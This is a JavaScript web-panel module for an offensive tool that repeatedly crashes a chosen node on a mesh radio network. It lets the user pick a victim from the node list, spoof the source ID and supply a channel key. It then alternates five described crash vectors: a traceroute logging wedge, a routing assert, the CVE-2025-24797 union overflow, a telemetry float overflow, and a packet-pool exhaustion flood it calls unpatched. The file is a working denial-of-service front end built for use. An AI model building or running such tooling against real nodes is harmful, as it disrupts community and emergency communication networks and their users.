// trkill (Crash) — web UI, co-located with its device code (trkill.h/.cpp).
// A tool exports a panel descriptor { id, label, view }; app.js registers it
// as a tab. Sends known crash-causing packets at a victim, one after another
// when several vectors are checked:
//  - traceroute: minimal traceroute request from an unknown source; on
//    vulnerable nodes (notably ESP32-C6) the %f reply logging wedges the CPU
//    -> interrupt watchdog reboot.
//  - routing: GHSA-4q84 want_response Routing packet; assert(0) in
//    allocReply() on firmware before dc100e4d3 (2025-03-16).
//  - union: CVE-2025-24797 decoded/encrypted union overflow; the victim's own
//    rebroadcast memcpy overflows radioBuffer (broadcast, fw < 2.6.2).
//  - telemetry: metrics at FLT_MAX overflow dtostrf's char[33] on the OLED
//    render path (nRF52/RP2040/STM32; upstream #10862, fixed only on 2.8-dev).

import { state, el } from "@nemanjan00/qrp";
import { http } from "../../web/src/client.js";
import { nodes, nodesMeta } from "../../web/app.js";  // shared node registry (deferred use — import cycle is safe)

const api = http(""); // same-origin

const tk = state({
  target: "",   // victim node id (hex) — must be a real node
  from: "",     // spoofed source (empty = fresh random unknown id per packet)
  interval: 500,
  count: 0,     // 0 = continuous
  channel: 8,
  key: "AQ==",
  vecTraceroute: true,   // crash vectors — several on = alternate per packet
  vecRouting: false,
  vecUnion: false,
  vecTelemetry: false,
  vecPool: false,
  running: false,
});

// Channel/key registry for the picker — fetched from the device (same store the
// Channels/Keys editors use), so picking a channel prefills its hash + key.
const picker = state({ channels: [], keys: [] });
function loadPicker() {
  api.getChannels().then((c) => (picker.channels = c.channels || [])).catch(() => {});
  api.getKeys().then((k) => (picker.keys = k.keys || [])).catch(() => {});
}
loadPicker();
function pickChannel(idx) {
  const c = picker.channels[idx];
  if (!c) return; // "(custom)"
  tk.channel = c.hash || 0;
  const key = picker.keys.find((k) => k.id === c.key_id);
  tk.key = key && key.psk && key.psk.length ? btoa(String.fromCharCode(...key.psk)) : "AQ==";
}

async function start() {
  const target = (parseInt(tk.target.replace(/^!/, ""), 16) || 0) >>> 0;
  if (!target) return; // no victim picked
  if (!window.confirm("Crash this node?\nWatchdog-reboots the target (esp. ESP32-C6) for as long as it runs. Only on a mesh you are authorized to test.")) return;
  const key = tk.key ? Uint8Array.from(atob(tk.key), (c) => c.charCodeAt(0)) : new Uint8Array(0);
  await api.traceCrash({
    target,
    from: (parseInt(tk.from, 16) || 0) >>> 0,
    channel: tk.channel | 0,
    key,
    count: tk.count | 0,
    interval_ms: tk.interval | 0,
    traceroute: !!tk.vecTraceroute,
    routing: !!tk.vecRouting,
    union_overflow: !!tk.vecUnion,
    telemetry_float: !!tk.vecTelemetry,
    pool_exhaust: !!tk.vecPool,
  });
  tk.running = true;
}

async function stop() {
  await api.traceCrash({ stop: true });
  tk.running = false;
}

function view() {
  return el("div", { class: "blast" }, [
    el("div", { class: "section-title" }, "CRASH"),
    el("p", { class: "dim" }, "DoS via known crash vectors — watchdog/assert-reboots the victim while running (pick vectors below)"),
    el("div", {}, () => {  // node-db picker — searching a raw hex id is a nightmare
      nodesMeta.rev; // subscribe (enumeration isn't per-key tracked in qrp)
      const entries = Object.entries(nodes);
      if (!entries.length) return el("span", {});
      return el("div", { class: "blast-row" }, [
        el("span", { class: "keylbl" }, "target from node db"),
        el("select", { class: "blast-in", onchange: (e) => { if (e.target.value) tk.target = e.target.value; } }, [
          el("option", { value: "" }, "(pick)"),
          ...entries.map(([id, n]) => {
            const hex = "!" + (id >>> 0).toString(16).padStart(8, "0");
            return el("option", { value: hex }, `${n.short || n.long} ${hex}`);
          }),
        ]),
      ]);
    }),
    el("div", { class: "blast-row" }, [
      el("span", { class: "keylbl" }, "target node hex"),
      el("input", { class: "blast-in", placeholder: "!1234abcd", spellcheck: "false", bind: [tk, "target"] }),
      el("span", { class: "keylbl" }, "from hex"),
      el("input", { class: "blast-in sm", placeholder: "random", bind: [tk, "from"] }),
    ]),
    el("div", { class: "blast-row" }, [
      el("span", { class: "keylbl" }, "interval ms"),
      el("input", { class: "blast-in sm", bind: [tk, "interval"] }),
      el("span", { class: "keylbl" }, "count (0=continuous)"),
      el("input", { class: "blast-in sm", bind: [tk, "count"] }),
    ]),
    el("div", {}, () => el("div", { class: "blast-row" }, [
      el("span", { class: "keylbl" }, "channel"),
      el("select", { class: "blast-in", onchange: (e) => pickChannel(+e.target.value) }, [
        el("option", { value: "-1" }, "(custom)"),
        ...picker.channels.map((c, i) => el("option", { value: String(i) }, c.name || "(unnamed)")),
      ]),
      el("button", { class: "btn", onclick: loadPicker, title: "reload channels" }, "↻"),
    ])),
    el("div", { class: "blast-row" }, [
      el("span", { class: "keylbl" }, "channel hash"),
      el("input", { class: "blast-in sm", bind: [tk, "channel"] }),
      el("span", { class: "keylbl" }, "key (base64)"),
      el("input", { class: "blast-in", bind: [tk, "key"] }),
    ]),
    el("div", { class: "section-title" }, "CRASH VECTORS (several on = alternate per packet)"),
    el("label", { class: "blast-row", title: "minimal traceroute request from an unknown source — %f reply logging wedges single-core nodes (confirmed ESP32-C6), v2.5.0+" }, [
      el("input", { type: "checkbox", bind: [tk, "vecTraceroute"] }),
      el("span", { class: "keylbl" }, "traceroute (%f wedge, C6)"),
    ]),
    el("label", { class: "blast-row", title: "GHSA-4q84 want_response Routing packet — assert(0) in allocReply() on firmware before 2025-03-16 (dc100e4d3)" }, [
      el("input", { type: "checkbox", bind: [tk, "vecRouting"] }),
      el("span", { class: "keylbl" }, "routing assert (fw < 2025-03-16)"),
    ]),
    el("label", { class: "blast-row", title: "CVE-2025-24797 union overflow — malformed Data corrupts encrypted.size; victim's own rebroadcast memcpy overflows radioBuffer. Broadcast, fw < 2.6.2" }, [
      el("input", { type: "checkbox", bind: [tk, "vecUnion"] }),
      el("span", { class: "keylbl" }, "union overflow (fw < 2.6.2, bcast)"),
    ]),
    el("label", { class: "blast-row", title: "telemetry metrics at FLT_MAX — screen renders via dtostrf into char[33] and overflows on nRF52/RP2040/STM32 (upstream #10862, fixed only on 2.8-dev). Broadcast; victim needs a screen showing telemetry" }, [
      el("input", { type: "checkbox", bind: [tk, "vecTelemetry"] }),
      el("span", { class: "keylbl" }, "telemetry float (nRF52 scr / C6 %f)"),
    ]),
    el("label", { class: "blast-row", title: "flood-assisted: DMs routed via next_hop=victim park retransmission entries until the static packet pool drains and an RX/relay/ack alloc derefs NULL (audit 2026-08, no upstream fix). nRF52/RP2040/ESP32-no-PSRAM, any version. Needs the target set; keep it running" }, [
      el("input", { type: "checkbox", bind: [tk, "vecPool"] }),
      el("span", { class: "keylbl" }, "pool exhaust (nRF52/RP2040, flood)"),
    ]),
    el("div", { class: "blast-row" }, [
      el("button", { class: () => "btn go" + (tk.running ? " on" : ""), onclick: start }, "start"),
      el("button", { class: "btn", onclick: stop }, "stop"),
      el("span", { class: () => "blast-stat" + (tk.running ? " on" : "") }, () => (tk.running ? "● crashing" : "idle")),
    ]),
  ]);
}

export default { id: "trkill", label: "crash", view };
